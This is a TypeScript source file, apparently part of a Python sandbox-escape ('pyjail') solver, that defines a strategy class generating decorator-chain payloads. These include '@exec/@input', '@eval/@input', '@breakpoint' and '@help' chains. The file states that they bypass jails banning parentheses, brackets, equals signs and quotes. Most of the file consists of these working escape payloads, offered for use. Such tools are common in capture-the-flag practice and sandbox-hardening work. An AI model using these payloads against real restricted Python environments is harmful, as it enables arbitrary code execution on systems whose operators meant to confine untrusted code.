import type { LimitationState } from '../../../types';
import type { ChainResult } from '../types';
import type { SolverStrategy } from './types';
import { chainToResult } from './types';

/**
 * Decorator chain strategy — uses Python's @decorator syntax to invoke
 * functions without parentheses, brackets, or equals signs.
 *
 * Bypasses jails that ban: ( ) [ ] = ' "
 *
 * Payloads produced:
 * - @exec + @input — decorator chain code execution
 * - @eval + @input — decorator chain for eval-only contexts
 * - @breakpoint — drops into pdb debugger
 * - @help — opens interactive help
 * - Direct decorator call — invokes user-provided identifier as decorator
 */
export class DecoratorChainStrategy implements SolverStrategy {
  name = 'DecoratorChain';
  description = 'Python @decorator syntax to execute code without parentheses, brackets, or equals';

  solve(code: string, limitations: LimitationState): ChainResult[] {
    const results: ChainResult[] = [];

    // Skip if no __builtins__ (decorators use built-in functions)
    if (limitations.keywordBlacklist?.includes('__builtins__')) {
      return results;
    }

    // @exec / @input decorator chain — executes code without ()[]=
    // Uses \r as line separator since single-line Python
    results.push(chainToResult({
      payload: `@exec\r@input\rclass a:pass`,
      technique: 'Decorator Chain: @exec/@input (bypasses ()[]=)',
    }));

    // @eval / @input decorator chain — for eval-only contexts
    results.push(chainToResult({
      payload: `@eval\r@input\rclass a:pass`,
      technique: 'Decorator Chain: @eval/@input (bypasses ()[]=)',
    }));

    // @breakpoint — drops into pdb
    results.push(chainToResult({
      payload: `@breakpoint\rclass a:pass`,
      technique: 'Decorator Chain: @breakpoint pdb escape',
    }));

    // @help — opens interactive help
    results.push(chainToResult({
      payload: `@help\rclass a:pass`,
      technique: 'Decorator Chain: @help interactive help',
    }));

    // Decorator that invokes the user's code directly
    // When code looks like a simple identifier, use it directly as a decorator
    if (!code.includes(' ') && !code.includes("'") && !code.includes('"') && !code.includes('lambda') && !code.includes('if') && !code.includes('for') && !code.includes('while') && !code.includes('import') && /^[a-zA-Z_][a-zA-Z0-9_.]*$/.test(code)) {
      results.push(chainToResult({
        payload: `@${code}\rclass a:pass`,
        technique: `Decorator Chain: @${code} direct call`,
      }));
    }

    return results;
  }
}
